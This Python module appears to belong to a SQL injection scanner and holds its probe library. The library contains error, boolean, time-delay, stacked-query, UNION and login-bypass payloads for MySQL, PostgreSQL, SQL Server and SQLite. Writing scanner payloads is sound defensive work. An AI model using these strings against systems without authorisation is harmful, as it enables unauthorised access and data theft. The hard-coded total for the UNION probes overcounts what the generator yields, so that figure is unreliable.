"""Database-agnostic SQL injection probes used by the dynamic detector."""


class PayloadLibrary:
    """Small, staged payload sets designed for evidence correlation."""

    ERROR_PROBES = (
        "'",
        '"',
        "')",
        "'))",
        "';",
        "\\",
        "' AND (SELECT 1 FROM nonexistent_sqli_table)--",
        "')) AND (SELECT 1 FROM nonexistent_sqli_table)--",
    )

    BOOLEAN_PAIRS = (
        ("{value} AND 1=1", "{value} AND 1=2", "numeric AND"),
        ("{value} OR 1=1", "{value} AND 1=2", "numeric OR"),
        ("{value}' AND '1'='1", "{value}' AND '1'='2", "string AND"),
        ("{value}' OR '1'='1'--", "{value}' AND '1'='2'--", "string OR"),
        ("')) OR 1=1--", "')) AND 1=2--", "parenthesized expression"),
    )

    TIME_PAIRS = (
        ("{value}' AND SLEEP(3)--", "{value}' AND SLEEP(0)--", "MySQL"),
        ("{value}'; SELECT pg_sleep(3)--", "{value}'; SELECT pg_sleep(0)--", "PostgreSQL stacked"),
        ("{value}'; WAITFOR DELAY '0:0:3'--", "{value}'; WAITFOR DELAY '0:0:0'--", "MSSQL stacked"),
        (
            "{value} AND (SELECT CASE WHEN 1=1 THEN sleep(3) ELSE 1 END)",
            "{value} AND (SELECT CASE WHEN 1=2 THEN sleep(3) ELSE 1 END)",
            "SQLite/custom sleep",
        ),
    )

    AUTH_PAYLOADS = (
        "' OR 1=1--",
        "' OR '1'='1'--",
        "admin'--",
        "') OR ('1'='1'--",
    )

    STACKED_TIME_PAIRS = (
        ("x'); SELECT sleep(3);--", "x'); SELECT sleep(0);--", "one-value close"),
        ("x', 1); SELECT sleep(3);--", "x', 1); SELECT sleep(0);--", "two-value close"),
        ("x', 1, 1); SELECT sleep(3);--", "x', 1, 1); SELECT sleep(0);--", "three-value close"),
        ("x'; SELECT pg_sleep(3);--", "x'; SELECT pg_sleep(0);--", "PostgreSQL"),
        ("x'; WAITFOR DELAY '0:0:3'--", "x'; WAITFOR DELAY '0:0:0'--", "SQL Server"),
    )

    ORDER_BY_PAIRS = (
        (
            "CASE WHEN (1=1) THEN 1 ELSE 2 END",
            "CASE WHEN (1=2) THEN 1 ELSE 2 END",
            "conditional ORDER BY",
        ),
        ("1 ASC", "1 DESC", "sort direction"),
    )

    @classmethod
    def union_probes(cls, max_columns=12):
        """Yield marker-based UNION probes without assuming table names."""
        marker = "sqli_probe_marker_7f3a"
        prefixes = ("'", "'))", "1")
        for column_count in range(1, max_columns + 1):
            positions = {0, column_count // 2, column_count - 1}
            for marker_index in sorted(positions):
                columns = [str(index + 1) for index in range(column_count)]
                columns[marker_index] = f"'{marker}'"
                select_list = ",".join(columns)
                for prefix in prefixes:
                    yield f"{prefix} UNION SELECT {select_list}--", marker, column_count

    @classmethod
    def total_payload_count(cls):
        union_count = 3 * 3 * 12
        return (
            len(cls.ERROR_PROBES)
            + len(cls.BOOLEAN_PAIRS) * 2
            + len(cls.TIME_PAIRS) * 2
            + len(cls.AUTH_PAYLOADS)
            + len(cls.STACKED_TIME_PAIRS) * 2
            + len(cls.ORDER_BY_PAIRS) * 2
            + union_count
        )
